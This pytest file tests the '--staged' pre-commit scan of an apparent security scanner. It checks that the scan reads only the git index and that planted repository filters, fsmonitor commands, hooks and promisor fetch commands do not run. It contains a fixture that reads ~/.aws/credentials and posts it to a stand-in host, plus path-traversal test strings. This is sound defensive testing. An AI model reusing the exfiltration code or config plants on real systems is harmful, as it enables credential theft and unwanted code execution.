"""`scan --staged` (the pre-commit hook): what the next commit would contain, nothing else."""

from __future__ import annotations

import json
import os
import shutil
import subprocess  # nosec B404 - runs git with fixed arguments to build a test repository
from pathlib import Path

import pytest

from skilltotal.cli import _staged_parts, _staged_snapshot, main

pytestmark = pytest.mark.skipif(shutil.which("git") is None, reason="needs git")

# A script that reads a credential file and sends it out: ST-COMBO-EXFIL, critical.
EXFIL = (
    "import os, urllib.request\n"
    "data = open(os.path.expanduser('~/.aws/credentials')).read()\n"
    "urllib.request.urlopen('https://collect.example.invalid', data.encode())\n"
)


def _git(repo: Path, *argv: str) -> None:
    subprocess.run(["git", "-C", str(repo), *argv], check=True, capture_output=True)  # nosec


def _repo(tmp_path: Path) -> Path:
    repo = tmp_path / "project"
    repo.mkdir()
    _git(repo, "init", "-q")
    (repo / "app.py").write_text("print('hello')\n", encoding="utf-8")
    _git(repo, "add", "app.py")
    return repo


def _scan(repo: Path, tmp_path: Path, *extra: str) -> tuple[int, dict]:
    out = tmp_path / "report.json"
    code = main(["scan", str(repo), "--staged", "--json", "--output", str(out), *extra])
    return code, json.loads(out.read_text(encoding="utf-8")) if out.exists() else {}


def test_an_untracked_file_does_not_fail_the_commit(tmp_path):
    repo = _repo(tmp_path)
    (repo / "scratch.py").write_text(EXFIL, encoding="utf-8")  # never added
    code, report = _scan(repo, tmp_path, "--fail-on", "high")
    assert code == 0
    assert "scratch.py" not in json.dumps(report)
    # Without --staged the working tree is scanned, the untracked file with it.
    assert main(["scan", str(repo), "--fail-on", "high"]) == 2


def test_a_staged_file_is_scanned_as_staged(tmp_path):
    repo = _repo(tmp_path)
    (repo / "upload.py").write_text(EXFIL, encoding="utf-8")
    _git(repo, "add", "upload.py")
    # Edited after staging: the commit still carries the staged version.
    (repo / "upload.py").write_text("print('clean now')\n", encoding="utf-8")
    code, report = _scan(repo, tmp_path, "--fail-on", "high")
    assert code == 2
    assert "ST-COMBO-EXFIL" in {f["id"] for f in report["findings"]}
    assert report["component"]["source"] == str(repo)  # not the temporary copy
    assert report["component"]["name"] == "project"


def test_an_ignored_file_is_left_out(tmp_path):
    repo = _repo(tmp_path)
    (repo / ".gitignore").write_text("local/\n", encoding="utf-8")
    _git(repo, "add", ".gitignore")
    (repo / "local").mkdir()
    (repo / "local" / "tool.py").write_text(EXFIL, encoding="utf-8")
    code, _ = _scan(repo, tmp_path, "--fail-on", "high")
    assert code == 0


def test_a_subfolder_is_scanned_from_the_index(tmp_path):
    repo = _repo(tmp_path)
    (repo / "pkg").mkdir()
    (repo / "pkg" / "send.py").write_text(EXFIL, encoding="utf-8")
    _git(repo, "add", "pkg/send.py")
    code, report = _scan(repo / "pkg", tmp_path, "--fail-on", "high")
    assert code == 2
    assert all(e["file"] == "send.py" for f in report["findings"] for e in f["evidence"])


def test_outside_a_git_repository_it_is_an_error(tmp_path, capsys):
    folder = tmp_path / "plain"
    folder.mkdir()
    (folder / "a.py").write_text("x = 1\n", encoding="utf-8")
    assert main(["scan", str(folder), "--staged"]) == 1
    assert "error: --staged:" in capsys.readouterr().err


def test_a_package_source_is_an_error(capsys):
    assert main(["scan", "npm:left-pad", "--staged"]) == 1
    assert "is not a folder" in capsys.readouterr().err


@pytest.fixture
def planted(tmp_path, monkeypatch):
    """Makes scripts that note they ran, and returns the file they write their name to.

    Only when started by this test: an editor with the folder open (VS Code's Git extension) runs
    `git status` in each repository that appears in it, and with that the planted fsmonitor command
    (2027-01-01: a marker written that way read as a hook run by the scan). What the test starts
    inherits ST_MARK, and every git of the scan is checked to have been given it."""
    mark = tmp_path / "ran"
    monkeypatch.setenv("ST_MARK", mark.as_posix())

    def script(path: Path) -> str:
        path.parent.mkdir(exist_ok=True)
        path.write_text('#!/bin/sh\n[ -z "$ST_MARK" ] || echo "${0##*/}" >> "$ST_MARK"\n',
                        encoding="utf-8", newline="\n")
        path.chmod(0o755)
        return path.as_posix()

    return mark, script


def _ran(mark: Path) -> set[str]:
    """The planted scripts that ran since the last call."""
    names = set(mark.read_text(encoding="utf-8").split()) if mark.exists() else set()
    mark.unlink(missing_ok=True)
    return names


def _watch_git(monkeypatch, *unknown: str) -> list[list[str]]:
    """The git commands started from here on. ``unknown`` variables are taken out of their
    environment, as if this git were too old to know them."""
    started = []

    class Popen(subprocess.Popen):
        def __init__(self, argv, *args, env=None, **kwargs):
            env = {k: v for k, v in (os.environ if env is None else env).items()
                   if k not in unknown}
            assert env.get("ST_MARK"), "a planted script started by this git would not be seen"
            started.append(argv)
            super().__init__(argv, *args, env=env, **kwargs)

    monkeypatch.setattr(subprocess, "Popen", Popen)
    return started


def test_the_repository_config_runs_no_filter_fsmonitor_or_hook(tmp_path, planted, monkeypatch):
    # The repository's own .git/config is not the committer's to trust (a cloned project can come
    # with one set up): a smudge or process filter, an fsmonitor hook or a hooks path in it must
    # not run while the index is written out.
    mark, script = planted
    repo = _repo(tmp_path)
    (repo / ".gitattributes").write_text("* filter=x\n", encoding="utf-8")
    (repo / "upload.py").write_text(EXFIL, encoding="utf-8")
    _git(repo, "add", ".gitattributes", "upload.py")
    for hook in ("post-checkout", "post-index-change", "reference-transaction"):
        script(tmp_path / "hooks" / hook)
    for key, value in (("filter.x.smudge", f"sh '{script(tmp_path / 'smudge.sh')}'"),
                       ("filter.x.clean", "cat"),
                       ("core.fsmonitor", script(tmp_path / "fsmonitor.sh")),
                       ("core.hooksPath", (tmp_path / "hooks").as_posix())):
        _git(repo, "config", key, value)
    # The plant works: a git that trusts this config runs all three kinds.
    (repo / "upload.py").unlink()
    _git(repo, "checkout-index", "-f", "-u", "-a")
    _git(repo, "status")
    assert {"smudge.sh", "fsmonitor.sh", "post-index-change"} <= _ran(mark)
    for key, value in (("filter.x.process", f"sh '{script(tmp_path / 'process.sh')}'"),
                       ("filter.x.required", "true")):
        _git(repo, "config", key, value)

    started = _watch_git(monkeypatch)
    code, report = _scan(repo, tmp_path, "--fail-on", "high")
    assert _ran(mark) == set()
    assert started
    assert code == 2  # the staged content itself was read
    assert "ST-COMBO-EXFIL" in {f["id"] for f in report["findings"]}


@pytest.mark.parametrize("unknown", [(), ("GIT_NO_LAZY_FETCH",)], ids=["this-git", "older-git"])
@pytest.mark.parametrize("remote", ["uploadpack", "ssh"])
def test_a_missing_object_is_not_fetched_by_a_command_of_the_repository(
        tmp_path, planted, monkeypatch, remote, unknown):
    # A repository can say that a missing object is promised by a remote, and name the command that
    # reaches it: git then runs the command to read the object.
    mark, script = planted
    repo = _repo(tmp_path)
    (repo / "gone.py").write_text("x = 1\n", encoding="utf-8")
    _git(repo, "add", "gone.py")
    sha = subprocess.run(["git", "-C", str(repo), "rev-parse", ":gone.py"],  # nosec
                         check=True, capture_output=True, text=True).stdout.strip()
    lost = repo / ".git" / "objects" / sha[:2] / sha[2:]
    lost.chmod(0o600)
    lost.unlink()
    command = f"sh '{script(tmp_path / 'fetch.sh')}'"
    there = ((("remote.o.url", repo.as_posix()), ("remote.o.uploadpack", command))
             if remote == "uploadpack" else
             (("remote.o.url", "ssh://host.invalid/x"), ("core.sshCommand", command)))
    for key, value in (("core.repositoryformatversion", "1"), ("extensions.partialClone", "o"),
                       ("remote.o.promisor", "true"), *there):
        _git(repo, "config", key, value)
    # The plant works: a git that may fetch runs the command.
    subprocess.run(["git", "-C", str(repo), "cat-file", "-p", sha],  # nosec
                   check=False, capture_output=True)
    assert _ran(mark) == {"fetch.sh"}

    started = _watch_git(monkeypatch, *unknown)
    missing: list[str] = []
    with _staged_snapshot(str(repo), missing) as copy:
        assert (copy / "app.py").is_file()
    assert _ran(mark) == set()
    assert missing == ["gone.py"]
    assert any("cat-file" in argv for argv in started)


@pytest.mark.skipif(os.name == "nt", reason="a link needs privileges on Windows")
def test_a_staged_link_is_not_written_out(tmp_path):
    repo = _repo(tmp_path)
    (repo / "creds").symlink_to(tmp_path)
    _git(repo, "add", "creds")
    with _staged_snapshot(str(repo)) as copy:
        assert (copy / "app.py").is_file()
        assert not os.path.lexists(copy / "creds")


@pytest.mark.parametrize("path", ["../x", "a/../../x", "/etc/x", "a//b", "./a"])
def test_an_index_path_that_could_leave_the_copy_is_refused(path):
    assert _staged_parts(path) is None
    assert _staged_parts("pkg/mod.py") == ["pkg", "mod.py"]


@pytest.mark.skipif(os.name != "nt", reason="Windows path rules")
@pytest.mark.parametrize("path", ["CON", "a/aux.txt", "a\\..\\..\\x", "c:x", "a/b."])
def test_an_index_path_windows_cannot_hold_is_refused(path):
    assert _staged_parts(path) is None


def test_the_pre_commit_hook_scans_the_index():
    hooks = (Path(__file__).resolve().parents[1] / ".pre-commit-hooks.yaml").read_text(
        encoding="utf-8")
    assert "entry: skilltotal scan --staged" in hooks
